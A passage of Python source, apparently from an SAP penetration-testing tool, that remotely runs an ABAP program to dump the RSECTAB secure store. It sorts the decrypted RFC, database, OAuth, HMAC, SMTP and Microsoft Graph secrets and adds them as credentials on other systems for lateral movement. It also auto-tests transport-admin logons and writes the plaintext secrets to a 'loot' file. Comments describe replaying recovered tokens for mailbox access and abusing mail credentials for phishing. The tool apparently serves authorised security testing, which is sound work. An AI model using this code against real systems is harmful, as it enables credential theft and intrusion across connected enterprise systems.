    INSTALL_AND_RUN attempt.

    Returns ``(rows, fm_name)`` where rows is a list of
    ``(ident, data_hex)`` tuples or ``None`` if the FM was not
    available.  ``fm_name`` is the RFC function module the target
    actually accepted — ``RFC_ABAP_INSTALL_AND_RUN`` or
    ``/SAPDS/RFC_ABAP_INSTALL_RUN`` — so callers can surface the
    exact FM in status/summary output.
    """
    try:
        if soap_session is not None:
            # SOAP path — bypass pyrfc + create_tcpip_destination
            # + the gateway-port retry storm.
            res = soap_session.install_and_run(
                _ABAP_READ_RSECTAB, "ZSECSTORE")
        else:
            with sapmap_rfc._get_connection(node, creds) as conn:
                res = sapmap_rfc._run_abap_program(
                    conn, _ABAP_READ_RSECTAB, "ZSECSTORE")

        fm_name = res.get("fm_name")

        if not res.get("success") and "not available" in (res.get("error") or ""):
            return None, fm_name  # FM not available — caller will fall back

        if not res.get("success"):
            client_label = creds.client if creds else "?"
            print(f"[-] {node.sid} client {client_label}: "
                  f"SecStore ABAP exec error: {res.get('error')}")
            return None, fm_name

        output = res.get("output", [])
        print(f"[*] SecStore ABAP output: {len(output)} lines")
        if output:
            # Show first few lines for diagnostics
            for i, line in enumerate(output[:3]):
                print(f"    line {i}: {line[:120]}{'...' if len(line) > 120 else ''}")

        # Parse 3-line groups: ~~~I (ident), ~~~A (hex part1), ~~~B (hex part2)
        rows = []
        cur_ident = None
        cur_hex   = ""
        for line in output:
            if line.startswith("~~~TOTAL:"):
                total = line.split(":", 1)[1].strip()
                print(f"[*] SecStore ABAP: {total} rows in RSECTAB")
                continue
            if line.startswith("~~~I"):
                # Flush previous entry
                if cur_ident is not None and cur_hex:
                    rows.append((cur_ident, cur_hex.replace(" ", "").upper()))
                cur_ident = line[4:].strip()
                cur_hex   = ""
            elif line.startswith("~~~A"):
                cur_hex = line[4:].strip()
            elif line.startswith("~~~B"):
                cur_hex += line[4:].strip()
        # Flush last entry
        if cur_ident is not None and cur_hex:
            rows.append((cur_ident, cur_hex.replace(" ", "").upper()))
        return rows, fm_name

    except Exception as e:
        print(f"[-] SecStore ABAP read failed: {format_rfc_exception(e)}")
        return None, None


def _read_rsectab_via_rfc(node, creds, soap_session=None) -> list | None:
    """Fallback: read RSECTAB via RFC_READ_TABLE (unreliable for RAW fields).

    When ``soap_session`` is supplied, routes the RFC_READ_TABLE call
    via SOAP-RFC.  Bypasses the 60s pyrfc-on-3340 timeout on firewalled
    HTTP-only targets.
    """
    try:
        if soap_session is not None:
            r = soap_session.read_table(
                "RSECTAB",
                fields=["IDENT", "DATA"],
                max_rows=9999,
            )
            if not r.get("ok"):
                print(f"[-] SecStore RFC_READ_TABLE failed: "
                      f"{r.get('error', 'unknown')[:200]}")
                return None
            raw_rows = r["rows"]
        else:
            raw_rows = sapmap_rfc.read_table(
                node, "RSECTAB",
                fields=["IDENT", "DATA"],
                where="", max_rows=9999, creds=creds,
            )
        rows = []
        for r in raw_rows:
            ident    = (r.get("IDENT") or "").strip()
            data_hex = (r.get("DATA") or "").strip().replace(" ", "").upper()
            rows.append((ident, data_hex))
        return rows
    except Exception as e:
        print(f"[-] SecStore RFC_READ_TABLE failed: {format_rfc_exception(e)}")
        return None


# ---------------------------------------------------------------------------
# Categorisation and map integration
# ---------------------------------------------------------------------------

def _http_url_host(url: str) -> str:
    """Extract the hostname from an http(s) URL.  Returns '' on failure."""
    try:
        from urllib.parse import urlparse
        return urlparse(url).hostname or ""
    except Exception:
        return ""


# Regex patterns for parsing IDENT strings
_RE_RFC_WITH_USER = re.compile(
    r"^/RFC/([A-Za-z0-9_]+)@([A-Z0-9]{3})(?:CLNT(\d{3}))?(?:\.|$)"
)
_RE_RFC_SIMPLE = re.compile(r"^/RFC/(.+)$")
_RE_DBCON = re.compile(r"^/DBCON/(.+)$")
_RE_CTS = re.compile(r"^/CTS/")
_RE_STRUST = re.compile(r"^/STRUST_PSE_PIN/")
_RE_HMAC = re.compile(r"^/HMAC_INDEP/")
# Issue #21 PR 5 — broadened HMAC catchers for application-specific
# namespaces operators find in the wild beyond the canonical
# /HMAC_INDEP/ (Solman Diagnostics, Fiori URL signing, custom Z
# frameworks).  Ordered so the broad ``[A-Z]+/HMAC_`` fallback
# only fires when the specific prefixes don't match.
_RE_HMAC_APP = re.compile(
    r"^/(?P<ns>SMD|SIGNALL|SEC|BC|ZSEC|[A-Z]{3,10})/HMAC(?:[_/]|$)"
)
# App-hint dictionary — informs the operator which signing framework
# the key likely belongs to.  Default '' (unknown) when the namespace
# is not recognised; the GUI uses this to decide whether to render
# the operator-forge hint or just the raw-key fingerprint.
_HMAC_APP_HINTS: dict = {
    "HMAC_INDEP": "generic CL_HMAC_SECURE_STORE (SAP Note 1920323)",
    "SMD":        "SMD / SolMan Diagnostics URL signing",
    "SIGNALL":    "custom integrator signing framework",
    "SEC":        "Fiori CL_SEC_BASIC_HTTP_HMAC URL signing",
    "BC":         "SAP Basis framework (varies by sub-namespace)",
    "ZSEC":       "customer Z-namespace — operator to classify",
}
# OAuth 2.0 Client secret stored against the CLIENT_UUID from
# OA2C_CLIENT.  /OA2C/CS_<32HEX>_<NN>: the hex blob is the CLIENT_UUID
# with hyphens stripped, NN is a sequence number for rotated secrets.
_RE_OA2C_CS = re.compile(
    r"^/OA2C/CS_([0-9A-Fa-f]{32})_(\d+)\s*$")
# Issue #21 PR 4 — /SOAP RUNTIME/ consumer-proxy credentials.
# Three sibling namespaces across SOA Manager versions:
#   /SOAP RUNTIME/<proxy>(/<logical_port>)
#   /WSP_<proxy>
#   /SRT/<proxy>
# All stamp category='soap_consumer' + proxy_name + logical_port.
# NEVER categorises /SOAPUI/ or arbitrary Z-namespaces containing
# 'soap' — the regex is anchored on the canonical prefixes.
_RE_SOAP_RUNTIME = re.compile(
    r"^(?:/SOAP RUNTIME/|/WSP_|/SRT/)([^/]+)(?:/([^/]+))?"
)
# Issue #21 PR 3 — /SEC/BASIC/ HTTP basic-auth credential pairs and
# /GRAPH/ Microsoft Graph OAuth2 bearer+refresh tokens.  Both
# previously fell through to category='other' with no parsed fields.
# Anchored regexes (not prefix-substring) to avoid false-positives
# on customer namespaces that happen to contain /SEC/ or /GRAPH/.
#   /SEC/BASIC/<app_id>            — single-user basic creds
#   /SEC/BASIC/<app_id>/<user_id>  — per-user basic creds
#   /GRAPH/<tenant>                — Microsoft 365 tenant OAuth2 blob
#   /GRAPH/<tenant>/<client_id>    — per-client token
_RE_SEC_BASIC = re.compile(r"^/SEC/BASIC/([^/]+)(?:/(.+))?$")
_RE_GRAPH     = re.compile(r"^/GRAPH/([^/]+)(?:/(.+))?$")
# Issue #21 PR 1 — SMTP outbound-relay passwords.
#   BC_SX_SMTP            — single-node default SCOT SMTP password
#   BC_SX_SMTP_<node_id>  — per-node SCOT SMTP password (multi-relay)
#   /SMTP/<node_id>       — alternate ident shape for the same creds
#   /SAPSMTP/<...>        — kernel SMTP test-user slot
#   /BC/XOAUTH2/<app>/... — OAuth2 refresh tokens for O365/Gmail mail
#                           (previously fell through to 'other' — the
#                           modern replacement for AUTH LOGIN creds)
# Anchored regex replaces the pre-PR-1 `'SMTP' in ident.upper()`
# substring match, which would false-positively claim operator-named
# idents like MY_RFC_SMTP_BRIDGE or any custom Z-ident with "SMTP" in
# the name.  Group 1 captures the optional SCOT node id so the GUI
# panel + report can show which relay the password belongs to.
_RE_SMTP = re.compile(
    r"^(?:BC_SX_SMTP|/SMTP|/BC/XOAUTH2|/SAPSMTP)(?:[_/](?P<node>[^/\s]+))?"
)


def categorise_entry(entry: dict) -> dict:
    """Add category and parsed fields to a decrypted SecStore entry.

    Modifies and returns the entry dict with added keys:
      category    – rfc | db | cts | smtp | hmac | pse | other
      dest_name   – RFC destination name (rfc only)
      target_sid  – target SID parsed from ident (rfc only)
      rfc_user    – RFC logon user parsed from ident (rfc only)
      rfc_client  – client parsed from CLNTnnn (rfc only)
      mandt       – SAP client extracted from the MANDT prefix
    """
    raw_ident = entry.get("ident", "")

    # Strip the MANDT prefix that the ABAP program prepends.
    # Format: "NNN /path/..." or "    /path/..." (spaces/underscores for cross-client)
    mandt = ""
    ident = raw_ident
    m_prefix = re.match(r"^(\d{3}|[_ ]{3})\s+(.*)$", raw_ident)
    if m_prefix:
        mandt = m_prefix.group(1).strip().replace("_", "")
        ident = m_prefix.group(2)
    entry["mandt"] = mandt
    entry["ident_clean"] = ident

    # --- RFC destinations ---
    m = _RE_RFC_WITH_USER.match(ident)
    if m:
        entry["category"]   = "rfc"
        entry["rfc_user"]   = m.group(1)
        entry["target_sid"] = m.group(2)
        entry["rfc_client"] = m.group(3) or ""
        entry["dest_name"]  = ident[5:]  # everything after /RFC/
        return entry

    m = _RE_RFC_SIMPLE.match(ident)
    if m:
        dest = m.group(1)
        entry["category"]   = "rfc"
        entry["dest_name"]  = dest
        # If dest_name looks like a 3-char SID, use it as target_sid
        entry["target_sid"] = dest if re.match(r"^[A-Z][A-Z0-9]{2}$", dest) else ""
        entry["rfc_user"]   = ""
        entry["rfc_client"] = ""
        return entry

    # --- DB connections ---
    if _RE_DBCON.match(ident):
        entry["category"] = "db"
        return entry

    # --- CTS transport ---
    if _RE_CTS.match(ident):
        entry["category"] = "cts"
        return entry

    # --- SMTP (issue #21 PR 1: tightened from substring match) ---
    m = _RE_SMTP.match(ident)
    if m:
        entry["category"]      = "smtp"
        entry["smtp_node_id"]  = m.group("node") or ""
        # Flag OAuth2 mail secrets so the report/panel can show the
        # correct ATT&CK sub-technique (bearer token vs AUTH LOGIN
        # creds) and operators don't try AUTH LOGIN against an
        # /BC/XOAUTH2/ entry.
        entry["smtp_is_oauth"] = ident.startswith("/BC/XOAUTH2")
        return entry

    # --- HMAC signing keys (issue #21 PR 5: broadened) ---
    hmac_ns = ""
    if _RE_HMAC.match(ident):
        hmac_ns = "HMAC_INDEP"
    else:
        m = _RE_HMAC_APP.match(ident)
        if m:
            hmac_ns = m.group("ns")
    if hmac_ns:
        entry["category"]       = "hmac"
        entry["hmac_namespace"] = hmac_ns
        entry["hmac_app_hint"]  = _HMAC_APP_HINTS.get(hmac_ns, "")
        # SHA-256 is the modern default when the operator can't
        # pin the signing algorithm.  The forger (deferred to a
        # follow-up PR per plan) accepts an override.
        entry["hmac_alg_guess"] = "sha256"
        # Key length + SHA256 fingerprint (first 16 hex chars) —
        # both are safe to surface in GUI / report / telemetry;
        # the raw key bytes live only in entry['_raw_pw_b64']
        # for the operator to copy out-of-band.
        import base64 as _b64h, hashlib as _h
        raw_b64 = entry.get("_raw_pw_b64") or ""
        if raw_b64:
            try:
                raw_bytes = _b64h.b64decode(raw_b64)
                entry["hmac_key_length"] = len(raw_bytes)
                entry["hmac_key_fingerprint"] = (
                    _h.sha256(raw_bytes).hexdigest()[:16])
            except Exception:
                entry["hmac_key_length"] = 0
                entry["hmac_key_fingerprint"] = ""
        else:
            # Pre-PR-0 state file — no raw_pw_b64 stored.
            entry["hmac_key_length"] = len(entry.get("password") or "")
            entry["hmac_key_fingerprint"] = ""
        return entry

    # --- OAuth 2.0 client secret (transaction OA2C_CONFIG) ---
    m = _RE_OA2C_CS.match(ident)
    if m:
        entry["category"]    = "oauth2_client"
        entry["client_uuid"] = m.group(1).lower()
        entry["secret_seq"]  = m.group(2)
        return entry

    # --- /SOAP RUNTIME/ consumer-proxy credentials (issue #21 PR 4) ---
    m = _RE_SOAP_RUNTIME.match(ident)
    if m:
        entry["category"]             = "soap_consumer"
        entry["soap_proxy_name"]      = m.group(1) or ""
        entry["soap_logical_port"]    = m.group(2) or ""
        return entry

    # --- /SEC/BASIC/* HTTP basic-auth credential pairs (issue #21 PR 3) ---
    m = _RE_SEC_BASIC.match(ident)
    if m:
        entry["category"]      = "basic"
        entry["basic_app_id"]  = m.group(1)
        entry["basic_user_id"] = m.group(2) or ""
        return entry

    # --- /GRAPH/* Microsoft 365 OAuth2 artefacts (issue #21 PR 3) ---
    m = _RE_GRAPH.match(ident)
    if m:
        entry["category"]        = "graph"
        entry["graph_tenant"]    = m.group(1)
        entry["graph_client_id"] = m.group(2) or ""
        return entry

    # --- PSE / certificate PIN ---
    if _RE_STRUST.match(ident):
        entry["category"] = "pse"
        return entry

    entry["category"] = "other"
    return entry


def integrate_results(node, state, results: list):
    """Integrate decrypted SecStore results into the SAPMAP state.

    1. Store categorised entries on the node.
    2. Enrich existing RFC connections with decrypted passwords.
    3. Add credentials to target nodes on the map.
    """
    # Categorise every entry
    for entry in results:
        categorise_entry(entry)

    # Store on node
    node.secstore_entries = results

    rfc_entries = [e for e in results
                   if e.get("category") == "rfc" and e.get("password")]

    # --- Enrich existing connections (Type 3, G and H) ---
    for entry in rfc_entries:
        dest = entry.get("dest_name", "")
        if not dest:
            continue
        for conn in state.get_connections_from(node.sid):
            if conn.destination_name == dest:
                conn.secstore_password = entry["password"]
                label = ("HTTP" if is_http_like(conn)
                         else "RFC")
                print(f"[+] SecStore: enriched {label} dest {dest} "
                      f"with password")
                break

    # --- Add credentials to target nodes (Type-3 RFC) ---
    for entry in rfc_entries:
        target_sid = entry.get("target_sid", "")
        target_node = state.get_node(target_sid) if target_sid else None
        if not target_node:
            continue

        rfc_user  = entry.get("rfc_user", "")
        password  = entry["password"]
        client    = entry.get("rfc_client", "") or "000"

        if not rfc_user:
            continue

        # Avoid duplicates
        already = any(
            c.username.upper() == rfc_user.upper() and c.client == client
            for c in target_node.credentials
        )
        if not already:
            cred = Credentials(
                username=rfc_user,
                password=password,
                client=client,
                instance_nr=target_node.instance_nrs()[0] if target_node.instance_nrs() else "00",
                verified=False,
            )
            target_node.credentials.append(cred)
            print(f"[+] SecStore: added credentials {rfc_user}@{target_sid} "
                  f"client {client} (from RSECTAB)")

        # Create RFC connection if none exists yet
        existing = any(
            c.destination_name == entry.get("dest_name", "")
            for c in state.get_connections_from(node.sid)
        )
        if not existing:
            conn = RFCConnection(
                source_sid=node.sid,
                source_host=node.hostname or node.ip,
                target_sid=target_sid,
                target_host=target_node.hostname or target_node.ip,
                target_ip=target_node.ip,
                destination_name=entry.get("dest_name", ""),
                rfc_user=rfc_user,
                client=client,
                secstore_password=password,
            )
            state.add_connection(conn)
            print(f"[+] SecStore: created RFC connection {node.sid} → "
                  f"{target_sid} via {entry.get('dest_name', '')}")

    # --- Enrich HTTP destinations (Type G / Type H) ---
    # Type H/G RSECTAB rows have ident /RFC/<DESTNAME> — same cipher, same
    # decrypt path — but the RSECTAB ident rarely contains the username or
    # target SID.  Those come from RFCOPTIONS (U= field) parsed earlier
    # into conn.rfc_user.  Now that secstore_password is set (loop above),
    # resolve the HTTP connection's target to a known node by hostname
    # and — for Type H — create credentials there so the RFC-based
    # exploitation chain can pivot through.
    for conn in state.get_connections_from(node.sid):
        if not is_http_like(conn):
            continue
        if not conn.secstore_password or not conn.rfc_user:
            continue
        # Already resolved?
        if conn.target_sid:
            continue
        # Extract hostname from http_url
        _host = _http_url_host(conn.http_url)
        if not _host:
            continue
        target_node = state.find_node_by_host(hostname=_host, ip=_host)
        if not target_node or target_node.sid == node.sid:
            continue
        conn.target_sid = target_node.sid
        conn.target_host = target_node.hostname or target_node.ip
        conn.target_ip = target_node.ip
        print(f"[+] SecStore: resolved HTTP dest {conn.destination_name} "
              f"→ {target_node.sid} ({_host})")

        # For HTTP destinations with recovered creds, add the user+pw
        # as an unverified credential on the target node.  This lets
        # the main exploit chain try RFC logon (especially for Type H
        # where the HTTP user is often a valid ABAP dialog/service
        # user).
        client = conn.client or "000"
        already = any(
            c.username.upper() == conn.rfc_user.upper()
            and c.client == client
            for c in target_node.credentials
        )
        if not already:
            cred = Credentials(
                username=conn.rfc_user,
                password=conn.secstore_password,
                client=client,
                instance_nr=(target_node.instance_nrs()[0]
                             if target_node.instance_nrs() else "00"),
                verified=False,
            )
            target_node.credentials.append(cred)
            print(f"[+] SecStore: added HTTP-derived credentials "
                  f"{conn.rfc_user}@{target_node.sid} client {client} "
                  f"(from {conn.destination_name})")

    # --- Pair /DBCON/<CONNAME> entries with DBCON table rows ---
    # Issue #21 — every `db`-category secstore entry has a plaintext
    # password but no host / port / DBMS metadata.  DBCON table holds
    # the other half; join them into DBCONConnection edges on the node
    # so the panel + map can offer a direct-DB pivot.  Silent when no
    # `db` entries or when RFC_READ_TABLE is denied — the operator
    # gets a hint in the console either way.
    try:
        db_entries_present = any(
            e.get("category") == "db" and e.get("password")
            for e in results)
        if db_entries_present:
            from sap_dbcon_probe import integrate_dbcon_from_secstore
            _creds = None
            try:
                _creds = node.best_credentials()
            except Exception:
                pass
            integrate_dbcon_from_secstore(node, state, _creds)
    except Exception as _e:
        print(f"[!] SecStore: DBCON pair failed on {node.sid} — "
              f"{type(_e).__name__}: {_e}")

    # CTS/TMS pairing — same shape as DBCON.  Fires when at least
    # one RFC entry looks like a TMSADM cross-domain destination.
    # Skipped otherwise so we don't burn a TMSCSYS read on systems
    # with no cross-system transport rights.
    try:
        tms_present = any(
            e.get("category") == "rfc" and e.get("password")
            and "TMSADM@" in (e.get("ident_clean") or e.get("ident") or "")
            for e in results)
        if tms_present:
            from sap_tms_probe import (integrate_tms_from_secstore,
                                         probe_tms_destination)
            _creds = None
            try:
                _creds = node.best_credentials()
            except Exception:
                pass
            added = integrate_tms_from_secstore(node, state, _creds)
            # Auto-test each fresh TMSADM destination — transport
            # propagation needs logon_ok=True, and running the probe
            # implicitly here saves the operator from a manual
            # right-click → Test on every cylinder.  Idempotent:
            # destinations that already carried logon_ok from a
            # prior run are skipped.
            to_test = [d for d in (added or [])
                        if not getattr(d, "logon_ok", False)]
            if to_test:
                print(f"[*] {node.sid}: auto-testing {len(to_test)} "
                      f"TMSADM destination(s) (prereq for Propagate "
                      f"Transport)")
                for d in to_test:
                    try:
                        probe_tms_destination(d, state=state)
                    except Exception as _pe:
                        print(f"[!] {node.sid}: TMS auto-test crashed "
                              f"on TMSADM@{d.target_sid}: "
                              f"{type(_pe).__name__}: {_pe!s}")
    except Exception as _e:
        print(f"[!] SecStore: TMS pair failed on {node.sid} — "
              f"{type(_e).__name__}: {_e}")

    # --- HMAC signing-key finding emission (issue #21 PR 5) ---
    # Surfacing-only per plan: we never auto-forge a signed URL
    # (engagement-specific URL shape; operator forges in a notebook
    # with the exfiltrated raw key).  The finding credits the
    # SecStore primitive and lists the recovered key fingerprints
    # so the engagement report can show WHAT was recovered without
    # ever echoing the raw key bytes.
    try:
        hmac_entries = [e for e in results
                        if e.get("category") == "hmac"
                        and e.get("password")]
        if hmac_entries:
            from sapmap_findings import emit_finding
            namespaces = sorted({e.get("hmac_namespace") or "?"
                                 for e in hmac_entries})
            total_bytes = sum(e.get("hmac_key_length") or 0
                              for e in hmac_entries)
            msg = (
                f"{len(hmac_entries)} HMAC signing key(s) recovered "
                f"from ABAP SecStore ({total_bytes} bytes total) — "
                f"namespaces: {', '.join(namespaces)}.  Each key is "
                f"URL-forgery authority for the application that "
                f"consumes it; operator must identify the signing "
                f"URL template per engagement (SAPMAP does not auto-"
                f"forge).  Raw key bytes live only in the loot JSON "
                f"(mode 0600); report + GUI show SHA256 fingerprints "
                f"only.")
            emit_finding(
                "MEDIUM", node.sid, msg,
                ref="hmac.signing_key_recovered",
                attack_capability="creds.hmac_signing_key",
                meta={"hmac_namespaces": namespaces,
                      "n_entries":       len(hmac_entries),
                      "total_bytes":     total_bytes})
            print(f"[+] SecStore: {node.sid}: {len(hmac_entries)} "
                  f"HMAC signing key(s) recovered — "
                  f"namespaces: {namespaces}")
    except Exception as _e:
        print(f"[!] SecStore: hmac finding emit failed on "
              f"{node.sid} — {type(_e).__name__}: {_e}")

    # --- /SOAP RUNTIME/ finding emission (issue #21 PR 4) ---
    # Passive finding only — the outbound WSDL/auth probe is opt-in
    # via the GUI ctx-menu action (POST /api/node/<sid>/soap_consumer_probe)
    # because it opens outbound sockets to hosts named by the
    # decrypted SecStore and the operator needs to consent per
    # engagement scope.
    try:
        soap_entries = [e for e in results
                        if e.get("category") == "soap_consumer"
                        and e.get("password")]
        if soap_entries:
            from sapmap_findings import emit_finding
            proxies = sorted({e.get("soap_proxy_name") or "?"
                              for e in soap_entries})
            msg = (
                f"{len(soap_entries)} SOAP consumer-proxy "
                f"credential(s) recovered from ABAP SecStore — "
                f"proxies: {', '.join(proxies[:6])}"
                f"{' + ' + str(len(proxies)-6) + ' more' if len(proxies) > 6 else ''}.  "
                f"These are the passwords the ABAP kernel uses to "
                f"call OUT to external WS endpoints via "
                f"SOAMANAGER-registered consumer proxies.  Run the "
                f"'Probe SOAP consumer endpoints' ctx-menu action "
                f"to confirm reachability + auth.")
            emit_finding(
                "MEDIUM", node.sid, msg,
                ref="soap_consumer.credential_recovered",
                attack_capability="creds.soap_consumer",
                meta={"soap_proxies": proxies,
                      "n_entries": len(soap_entries)})
            print(f"[+] SecStore: {node.sid}: {len(soap_entries)} "
                  f"SOAP consumer credential(s) — "
                  f"proxies: {proxies[:5]}")
    except Exception as _e:
        print(f"[!] SecStore: soap finding emit failed on "
              f"{node.sid} — {type(_e).__name__}: {_e}")

    # --- /SEC/BASIC/ + /GRAPH/ finding emission (issue #21 PR 3) ---
    # Credit the SecStore primitive for recovering these on their
    # own findings.  Passive-only: no probe fires from
    # integrate_results — the /me validator is opt-in via the GUI
    # ctx-menu route /api/node/<sid>/graph_token_verify.
    try:
        basic_entries = [e for e in results
                         if e.get("category") == "basic"
                         and e.get("password")]
        if basic_entries:
            from sapmap_findings import emit_finding
            apps = sorted({e.get("basic_app_id") or "?"
                           for e in basic_entries})
            msg = (
                f"{len(basic_entries)} HTTP basic-auth credential(s) "
                f"recovered from ABAP SecStore — pairs with an RFC "
                f"destination (SM59 type G/H) whose target the "
                f"operator must identify out-of-band.  Apps: "
                f"{', '.join(apps)}.")
            emit_finding(
                "MEDIUM", node.sid, msg,
                ref="basic.credential_recovered",
                attack_capability="creds.basic_credential",
                meta={"basic_apps": apps,
                      "n_entries": len(basic_entries)})
            print(f"[+] SecStore: {node.sid}: {len(basic_entries)} "
                  f"/SEC/BASIC/ credential(s) recovered — "
                  f"apps: {apps}")
    except Exception as _e:
        print(f"[!] SecStore: basic finding emit failed on "
              f"{node.sid} — {type(_e).__name__}: {_e}")

    try:
        graph_entries = [e for e in results
                         if e.get("category") == "graph"
                         and e.get("password")]
        if graph_entries:
            from sapmap_findings import emit_finding
            tenants = sorted({e.get("graph_tenant") or "?"
                              for e in graph_entries})
            msg = (
                f"{len(graph_entries)} Microsoft Graph OAuth2 "
                f"token(s) recovered from ABAP SecStore — tenants: "
                f"{', '.join(tenants)}.  Replay to graph.microsoft.com "
                f"grants Graph API access as the SAP service account "
                f"(mail / calendar / Teams / directory read).  Run "
                f"the SecStore detail panel's 'Verify /GRAPH/ token' "
                f"ctx-menu action to confirm the bearer still works.")
            emit_finding(
                "HIGH", node.sid, msg,
                ref="graph.token_recovered",
                attack_capability="creds.graph_token",
                meta={"graph_tenants": tenants,
                      "n_entries": len(graph_entries)})
            print(f"[+] SecStore: {node.sid}: {len(graph_entries)} "
                  f"/GRAPH/ OAuth2 token(s) recovered — "
                  f"tenants: {tenants}")
    except Exception as _e:
        print(f"[!] SecStore: graph finding emit failed on "
              f"{node.sid} — {type(_e).__name__}: {_e}")

    # --- SMTP outbound-mail credential finding (issue #21 PR 1) ---
    # SecStore SMTP entries are outbound-relay AUTH LOGIN passwords
    # (or /BC/XOAUTH2/* bearer tokens) used by the ABAP kernel to
    # send transactional mail.  Before this PR they were stamped
    # category='smtp' and left on the node for the operator to find
    # by eye — no dedicated finding, no ATT&CK tag, no report
    # section.  Emit a MEDIUM finding so the engagement report flags
    # the exposure and the credentials surface alongside other
    # creds.* findings.
    #
    # NO probe here by design: the issue text pins SMTP as
    # "mostly defensive info"; an outbound AUTH LOGIN probe against
    # O365 / Google Workspace / Exchange is a classic IR trigger
    # (Smart Lockout, SIEM alerts), and the plaintext is already in
    # hand if the operator wants to reuse it manually.
    try:
        smtp_entries = [e for e in results
                        if e.get("category") == "smtp"
                        and e.get("password")]
        if smtp_entries:
            from sapmap_findings import emit_finding
            nodes_seen = sorted({
                e.get("smtp_node_id") or "<default>"
                for e in smtp_entries
            })
            n_oauth = sum(1 for e in smtp_entries if e.get("smtp_is_oauth"))
            n_login = len(smtp_entries) - n_oauth
            msg = (
                f"{len(smtp_entries)} SMTP credential(s) decrypted from "
                f"ABAP SecStore — exposes outbound-mail abuse "
                f"capability (internal spearphishing, data exfil via "
                f"email).  Nodes: {', '.join(nodes_seen)}.  "
                f"{n_login} AUTH-LOGIN password(s) + {n_oauth} "
                f"OAuth2 bearer token(s).")
            emit_finding(
                "MEDIUM", node.sid, msg,
                ref="smtp.credential_recovered",
                attack_capability="creds.smtp_outbound",
                meta={"smtp_nodes": nodes_seen,
                      "n_auth_login": n_login,
                      "n_oauth2":     n_oauth},
            )
            print(f"[+] SecStore: {node.sid}: {len(smtp_entries)} "
                  f"SMTP credential(s) decrypted — outbound-mail "
                  f"abuse surface")
    except Exception as _e:
        print(f"[!] SecStore: SMTP finding emit failed on {node.sid} — "
              f"{type(_e).__name__}: {_e}")


# ---------------------------------------------------------------------------
# Loot persistence
# ---------------------------------------------------------------------------

def save_loot(node_sid: str, results: list, loot_dir: str) -> str:
    """Save decrypted results as JSON loot file. Returns absolute file path.

    Uses :func:`sapmap_loot_io.write_loot_json` so the file lands at
    mode 0600 — SecStore loot contains plaintext RFC passwords, DBCON
    credentials, OAuth2 client secrets, HMAC signing keys and (as of
    issue #21) SMTP / SOAP / Basic / Graph bearer tokens.  Pre-issue
    #21 this writer used ``open(path, 'w')`` + the operator's umask,
    typically landing a world-readable 0644 file (defense-in-depth gap
    flagged in the 2026-11 codex security review).
    """
    from sapmap_loot_io import write_loot_json
    ts       = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = os.path.join(loot_dir, f"secstore_{node_sid}_{ts}.json")
    return write_loot_json(filename, results)
